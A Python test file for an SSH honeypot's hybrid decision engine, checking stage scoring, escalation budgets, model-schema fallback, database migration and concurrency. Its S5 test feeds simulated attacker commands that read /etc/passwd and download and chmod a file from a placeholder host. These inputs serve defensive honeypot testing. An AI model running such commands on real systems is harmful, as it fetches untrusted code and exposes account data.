"""Tests for Hybrid Decision Engine (S1-S5, budget preservation, schema safety, S5 timing)."""
from __future__ import annotations

import json
from pathlib import Path
from unittest.mock import patch
import pytest

from analysis.exp0_rules import PurePythonLogisticRegression
from gatekeeper.decision_api import DecisionEngine
from gatekeeper.feature_extractor import SessionFeatureExtractor
from sensor.adaptive_server import AdaptiveSessionAdapter, PersonaManager
from sensor.run_sensor import LifecycleBridge


def _seed_budget_denominator(engine: DecisionEngine, count: int = 9, offset: int = 1) -> None:
    for i in range(count):
        res = engine.decide(
            f"seed_{offset}_{i}",
            source_ip=f"198.51.{(offset + i) // 200}.{(offset + i) % 200 + 1}",
            stage="S1",
            features={},
            provenance="SYNTHETIC",
        )
        assert res["tier"] == "T1"


def test_hybrid_prevents_premature_s2_budget_consumption_and_allows_s3_ml(tmp_path: Path) -> None:
    """Core Sprint/Task verification: S2 login success must NOT spend discretionary slot before S3 ML."""
    engine = DecisionEngine(db_path=tmp_path / "hybrid.db", decision_mode="HYBRID", salt=b"hyb-salt")
    _seed_budget_denominator(engine, count=9)

    # Session #10 logs in successfully with standard OpenSSH features that score BELOW calibrated S3 threshold.
    low_ml_events = [
        {"eventid": "cowrie.session.connect", "src_ip": "198.51.1.50"},
        {"eventid": "cowrie.client.version", "version": "SSH-2.0-OpenSSH_8.9p1"},
        {"eventid": "cowrie.client.kex", "kexAlgs": ["curve25519-sha256"]},
        {"eventid": "cowrie.client.fingerprint", "hassh": "abc"},
        {"eventid": "cowrie.login.success", "username": "root"},
        {"eventid": "cowrie.session.params"},
    ]
    ext_low = SessionFeatureExtractor()
    for ev in low_ml_events[:5]:
        ext_low.ingest_event(ev)

    d_s2 = engine.decide("sess_low", "198.51.1.50", stage="S2", features=ext_low.extract_stage_features("S2"), provenance="SYNTHETIC")
    assert d_s2["tier"] == "T1"
    assert d_s2["rule_recommendation"] in ("T1", "T2")  # Login success rule evidence evaluated without consuming budget.
    assert "RULE_RECOMMENDATION" in d_s2["reason_codes"] or "S2_AUTH_DEFERRED_TO_S3" in d_s2["reason_codes"]

    ext_low.ingest_event(low_ml_events[5])
    d_s3_low = engine.decide("sess_low", "198.51.1.50", stage="S3", features=ext_low.extract_stage_features("S3"), current_tier=d_s2["tier"], provenance="SYNTHETIC")
    assert d_s3_low["tier"] == "T1"
    assert d_s3_low["ml_score"] < d_s3_low["ml_threshold"]
    assert "ML_BELOW_THRESHOLD" in d_s3_low["reason_codes"]

    # Session #11 also logs in at S2 (must remain T1), then has high S3 ML score -> gets the available T2 slot!
    high_ml_feats = {
        "cnt_session_connect": 1,
        "cnt_client_version": 0,
        "cnt_client_kex": 1,
        "cnt_client_fingerprint": 0,
        "cnt_login_failed": 0,
        "cnt_login_success": 1,
        "cnt_client_size": 1,
        "cnt_client_var": 0,
        "cnt_session_params": 5,
    }
    d_s2_b = engine.decide("sess_high", "198.51.1.51", stage="S2", features={"cnt_login_success": 1}, provenance="SYNTHETIC")
    assert d_s2_b["tier"] == "T1"

    d_s3_b = engine.decide("sess_high", "198.51.1.51", stage="S3", features=high_ml_feats, current_tier=d_s2_b["tier"], provenance="SYNTHETIC")
    assert d_s3_b["tier"] == "T2"
    assert d_s3_b["ml_score"] >= d_s3_b["ml_threshold"]
    assert abs(d_s3_b["ml_threshold"] - 0.045197) < 1e-6
    assert "ML_ABOVE_THRESHOLD" in d_s3_b["reason_codes"]


def test_hybrid_exhausted_budget_upward_only_memory_and_duplicate_idempotence(tmp_path: Path) -> None:
    engine = DecisionEngine(db_path=tmp_path / "budget_hyb.db", decision_mode="HYBRID")
    _seed_budget_denominator(engine, count=9)

    high_ml = {
        "cnt_session_connect": 1, "cnt_client_version": 0, "cnt_client_kex": 1,
        "cnt_client_fingerprint": 0, "cnt_login_failed": 0, "cnt_login_success": 1,
        "cnt_client_size": 1, "cnt_client_var": 0, "cnt_session_params": 2,
    }
    # First eligible S3 takes slot 1 (10 total sessions, limit=1).
    r1 = engine.decide("s_winner", "198.51.2.1", stage="S3", features=high_ml, provenance="SYNTHETIC")
    assert r1["tier"] == "T2"

    # Duplicate S3 call for s_winner retains T2 without consuming an extra slot or downgrading.
    r1_dup = engine.decide("s_winner", "198.51.2.1", stage="S3", features={"cnt_client_version": 1}, current_tier="T2", provenance="SYNTHETIC")
    assert r1_dup["tier"] == "T2"
    assert r1_dup["budget"]["escalated_sessions"] == 1

    # Next high-ML session is blocked because 10% cap is exhausted (11 sessions, limit=1).
    r2 = engine.decide("s_blocked", "198.51.2.2", stage="S3", features=high_ml, provenance="SYNTHETIC")
    assert r2["tier"] == "T1"
    assert r2["budget"]["blocked"] is True
    assert "BUDGET_BLOCKED" in r2["reason_codes"]

    # Already-T2 session never downgrades even when later features score below threshold.
    r_stay = engine.decide("s_winner", "198.51.2.1", stage="S4", features={"chaining_ops_count": 0}, current_tier="T2", provenance="SYNTHETIC")
    assert r_stay["tier"] == "T2"
    assert "MANDATORY_TIER_RETAINED" in r_stay["reason_codes"]

    # Returning visitor memory keeps T2 even when budget is blocked.
    engine.record_session("198.51.2.99", tier_served="T2")
    r_mem = engine.decide("s_ret", "198.51.2.99", stage="S1", features={}, provenance="SYNTHETIC")
    assert r_mem["tier"] == "T2"
    assert "VISITOR_MEMORY_RETAINED" in r_mem["reason_codes"]


def test_hybrid_rejects_corrupt_or_mismatched_model_schema(tmp_path: Path) -> None:
    bad_model = tmp_path / "bad_schema_model.json"
    bad_model.write_text(json.dumps({
        "model_type": "PurePythonLogisticRegression",
        "weights": [0.1, 0.2],
        "bias": 0.0,
        "mins": [0.0, 0.0],
        "ranges": [1.0, 1.0],
        "stage": "S3",
        "features": ["wrong_a", "wrong_b"],
        "threshold_10pct_budget": 0.045197,
    }), encoding="utf-8")

    engine = DecisionEngine(db_path=tmp_path / "bad_schema.db", decision_mode="HYBRID", model_path=bad_model)
    assert engine.model is None or not engine.model_valid
    _seed_budget_denominator(engine, count=9)
    res = engine.decide("s_bad_mod", "198.51.3.1", stage="S3", features={"cnt_login_success": 1, "has_pty": 1}, provenance="SYNTHETIC")
    assert res["fallback_used"] is True
    assert "MODEL_SCHEMA_MISMATCH" in res["reason_codes"] or "MODEL_UNAVAILABLE" in res["reason_codes"]


def test_hybrid_ignores_future_and_handles_missing_features_deterministically(tmp_path: Path) -> None:
    engine = DecisionEngine(db_path=tmp_path / "parity.db", decision_mode="HYBRID")
    base_feats = {"cnt_session_connect": 1, "cnt_login_success": 1}
    contaminated = {
        **base_feats,
        "cnt_command_input": 99,
        "cnt_file_upload": 5,
        "cnt_direct_tcpip_request": 3,
        "s4_cmd1_has_pipe": 1,
        "unknown_field": "bad",
        "cnt_client_size": float("nan"),
    }
    s1, _, _ = engine.score_features("S3", base_feats)
    s2, _, _ = engine.score_features("S3", contaminated)
    assert s1 == s2

    # Check feature ordering sensitivity against saved model directly.
    model, meta = PurePythonLogisticRegression.load_json(Path(__file__).resolve().parents[1] / "models" / "model_s3.json")
    row = [float(base_feats.get(name, 0)) for name in meta["features"]]
    assert abs(model.predict_proba_single(row) - s1) < 1e-12


def test_hybrid_s5_third_command_boundary_and_legacy_preservation(tmp_path: Path) -> None:
    """Verify experimental S5 aligns to 3rd command without changing DEFAULT or LAB_DEMO."""
    pm = PersonaManager(base_dir=tmp_path / "personas")

    # 1. DEFAULT & LAB_DEMO keep command 2 dispatch (existing contract).
    default_engine = DecisionEngine(db_path=tmp_path / "def_s5.db")
    with patch.object(default_engine, "decide", wraps=default_engine.decide) as spy_def:
        ad_def = AdaptiveSessionAdapter("198.51.4.1", "def_s5", default_engine, pm, provenance="LAB")
        ad_def.on_command_received("ls")
        ad_def.on_command_received("id")
        assert [c.kwargs.get("stage") or c.args[2] for c in spy_def.call_args_list] == ["S4", "S5"]

    # 2. HYBRID aligns S5 to 3rd command (cmd 1 -> S4, cmd 2 -> deferred, cmd 3 -> S5, cmd 4 -> no leakage).
    hyb_engine = DecisionEngine(db_path=tmp_path / "hyb_s5.db", decision_mode="HYBRID")
    _seed_budget_denominator(hyb_engine, count=19)
    dispatched_stages: list[str] = []
    orig_decide = hyb_engine.decide

    def spy_decide(*args, **kwargs):
        dispatched_stages.append(kwargs.get("stage"))
        return orig_decide(*args, **kwargs)

    hyb_engine.decide = spy_decide  # type: ignore[method-assign]
    ad_hyb = AdaptiveSessionAdapter(
        "198.51.4.2",
        "hyb_s5",
        hyb_engine,
        pm,
        provenance="LAB",
        s5_command_boundary=3,
    )
    ad_hyb.on_command_received("uname -a")          # cmd 1 -> S4 (no chain -> T1)
    assert dispatched_stages == ["S4"]
    assert ad_hyb.current_tier == "T1"

    ad_hyb.on_command_received("id")                # cmd 2 -> NO S5 dispatch yet!
    assert dispatched_stages == ["S4"]
    assert ad_hyb.current_tier == "T1"

    ad_hyb.on_command_received("cat /etc/passwd | grep root")  # cmd 3 -> S5 fires with cmds[:3]
    assert dispatched_stages == ["S4", "S5"]
    assert ad_hyb.current_tier == "T2"

    ad_hyb.on_command_received("wget http://example.com/a; chmod +x a")  # cmd 4 -> no extra S5 leak
    assert dispatched_stages == ["S4", "S5"]

    # LifecycleBridge automatically enables s5_command_boundary=3 when engine/client uses HYBRID.
    bridge = LifecycleBridge(client=hyb_engine, personas=pm, provenance="LAB", decision_mode="HYBRID")
    bridge.event({"eventid": "cowrie.session.connect", "session": "br1", "src_ip": "198.51.4.9"})
    assert bridge.sessions["br1"][0].s5_command_boundary == 3


def test_hybrid_missing_model_fallback_migration_and_concurrency(tmp_path: Path) -> None:
    from concurrent.futures import ThreadPoolExecutor
    import sqlite3

    # 1. Missing model under HYBRID falls back safely without crashing
    eng_missing = DecisionEngine(
        db_path=tmp_path / "missing_hyb.db",
        decision_mode="HYBRID",
        model_path=tmp_path / "nonexistent_s3.json",
    )
    _seed_budget_denominator(eng_missing, count=9)
    res = eng_missing.decide(
        "miss_s3",
        source_ip="198.51.5.1",
        stage="S3",
        features={"has_pty": 1, "cnt_login_success": 1},
        provenance="SYNTHETIC",
    )
    assert res["fallback_used"] is True
    assert "MODEL_UNAVAILABLE" in res["reason_codes"]
    assert res["tier"] == "T2"  # rule fallback (R2_pty_requested = 0.80 >= 0.65)

    # 2. Legacy DB migration preserves existing rows and adds decision_explanations
    legacy_db = tmp_path / "legacy_hyb.db"
    with sqlite3.connect(legacy_db) as conn:
        conn.execute(
            "CREATE TABLE decision_log(id INTEGER PRIMARY KEY, session_id TEXT, visitor_id TEXT, "
            "stage TEXT, score REAL, tier_decided TEXT, latency_ms REAL, timestamp TEXT)"
        )
        conn.execute("INSERT INTO decision_log VALUES(1, 'hist_1', 'vis_hist', 'S2', 0.7, 'T2', 0.3, '2026-01-01')")
    eng_mig = DecisionEngine(db_path=legacy_db, decision_mode="HYBRID")
    with sqlite3.connect(legacy_db) as conn:
        mode_val = conn.execute("SELECT decision_mode FROM decision_log WHERE session_id='hist_1'").fetchone()[0]
        assert mode_val == "DEFAULT"
        assert conn.execute("SELECT tier FROM session_budget WHERE session_id='hist_1'").fetchone() == (2,)
    eng_mig.decide("new_after_mig", source_ip="198.51.5.99", stage="S1", provenance="SYNTHETIC")

    # 3. Concurrent HYBRID S3 admissions respect the 10% budget cap
    conc_db = tmp_path / "conc_hyb.db"
    eng_conc = DecisionEngine(db_path=conc_db, decision_mode="HYBRID")
    _seed_budget_denominator(eng_conc, count=19, offset=50)
    high_ml = {
        "cnt_session_connect": 1, "cnt_client_version": 0, "cnt_client_kex": 1,
        "cnt_client_fingerprint": 0, "cnt_login_failed": 0, "cnt_login_success": 1,
        "cnt_client_size": 0, "cnt_client_var": 0, "cnt_session_params": 6,
    }
    with ThreadPoolExecutor(max_workers=5) as pool:
        outcomes = list(
            pool.map(
                lambda i: eng_conc.decide(
                    f"conc_{i}",
                    source_ip=f"198.51.6.{i + 1}",
                    stage="S3",
                    features=high_ml,
                    provenance="SYNTHETIC",
                ),
                range(5),
            )
        )
    assert sum(1 for r in outcomes if r["tier"] == "T2") == 2

